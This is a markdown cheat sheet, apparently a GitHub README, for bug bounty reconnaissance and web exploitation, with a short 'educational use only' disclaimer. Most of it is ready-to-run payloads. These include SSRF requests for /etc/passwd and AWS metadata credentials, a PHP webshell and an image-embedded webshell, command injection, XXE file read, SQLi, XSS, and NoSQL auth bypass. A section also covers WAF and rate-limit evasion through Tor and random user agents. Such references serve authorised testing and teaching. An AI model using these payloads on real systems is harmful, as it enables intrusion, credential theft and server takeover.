# -Website-App-Recon-Bug-Bounty-Essentials-

# Database & Web Exploitation Cheat Sheet

> ⚠️ For **educational & lab use only**.  
> Do not use these commands on systems without permission.  

---

## 🎯 Website & App Recon (Bug Bounty Essentials)

```bash
# Subdomain Enumeration
assetfinder target.com
amass enum -d target.com
subfinder -d target.com

# Subdomain Takeover Detection
nuclei -t subdomain-takeover -l subdomains.txt

# Web Technology Fingerprinting
whatweb target.com
wappalyzer-cli http://target.com

# Find Endpoints & Parameters
gau target.com | tee urls.txt
katana -u https://target.com
paramspider -d target.com

# Find Secrets/Keys in JS Files
getjsurls target.com | xargs -I % curl -s % | grep -E 'api_key|token|secret|password'

# Fuzz for Hidden Params
ffuf -u https://target.com/page.php?FUZZ=test -w params.txt -fs 0
```

---

## 🔥 Exploitation Techniques

### Authentication Bypass & Logic Flaws

```text
# Try default credentials: admin:admin, test:test, guest:guest
# Remove, change, or manipulate cookies/session tokens
# Try NoSQL injection: {"user":"admin", "pass":{"$ne":null}}
# Password reset poisoning (change email, intercept token)
# Try JWT tampering (none alg, base64 decode, modify, re-encode)
```

### SSRF & File Read

```bash
curl -X POST 'https://target.com/fetch?url=file:///etc/passwd'
curl -X POST 'https://target.com/fetch?url=http://127.0.0.1:8080/admin'
curl -X POST 'https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/' # AWS

# SSRF with DNS logging
curl -X POST 'https://target.com/fetch?url=http://your-burp-collaborator.com'
```

### Remote Code Execution & File Uploads

```bash
# Try uploading webshell: <?php system($_GET['cmd']); ?>
# Try .htaccess bypass for PHP upload on Apache
# Upload image with embedded PHP: GIF89a;<?php system($_GET['cmd']); ?>
# Zip Slip: upload zip with ../ to overwrite server files
```

### IDOR (Insecure Direct Object Reference)

```text
# Change user/account ID in URLs (e.g., /profile/123 -> /profile/1)
# Change document/file IDs, invoice numbers, etc
# Attempt to access other users' resources by incrementing/decrementing IDs
```

### Privilege Escalation

```text
# Register as low-priv user, check password reset, email change, role upgrade endpoints
# Look for vertical/horizontal privilege escalation via API endpoints
# Abuse misconfigured JWT/Session cookies for privilege escalation
```

---

## 🛠 Quick Vulnerability Checks

```bash
# XSS
curl 'https://target.com/page?search=<script>alert(1)</script>'

# Open Redirect
curl 'https://target.com/redirect?url=https://evil.com'

# Path Traversal
curl 'https://target.com/download?file=../../../../etc/passwd'

# SQLi (with sleep for blind)
curl 'https://target.com/item?id=1 AND SLEEP(5)--'

# Command Injection
curl 'https://target.com/ping?host=127.0.0.1;whoami'

# XXE
curl -X POST -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>' https://target.com/xml
```

---

## 🧑‍💻 Tools & Automation

```bash
# Automated Vulnerability Scanners
nuclei -u https://target.com
jaeles scan -u https://target.com

# Directory Discovery
gobuster dir -u https://target.com -w wordlist.txt -x php,asp,aspx
ffuf -u https://target.com/FUZZ -w wordlist.txt

# CORS Misconfig
curl -I https://target.com -H "Origin: https://evil.com"

# CMS Detection
wpscan --url https://target.com
droopescan scan drupal -u https://target.com
```

---

## 🛡️ Defensive Evasion & Stealth

```bash
# Use random user agents, tor, and proxies
sqlmap --random-agent --tor
ffuf -u https://target.com/FUZZ -w wordlist.txt -H "User-Agent: Mozilla/5.0"

# Adjust request timing to evade rate-limits or WAF
ffuf -u https://target.com/FUZZ -w wordlist.txt -rate 10

# Encode payloads to bypass filters
curl 'https://target.com/page?search=%3Cscript%3Ealert(1)%3C/script%3E'
```

---

## 🧩 Checklist for Initial Access

- Subdomains, endpoints, parameters found?
- Test for default credentials, auth bypass, session manipulation.
- Fuzz for hidden files, directories, admin panels.
- Check for SSRF, IDOR, file uploads, RCE, path traversal.
- Check for exposed config files (.env, .git, backup.sql, database.yml).
- Look for CORS misconfig, open redirects, XSS, SQLi, command injection.
- Use automation tools for quick scanning, but always validate manually.
- Always report bugs ethically via the bounty platform!

---
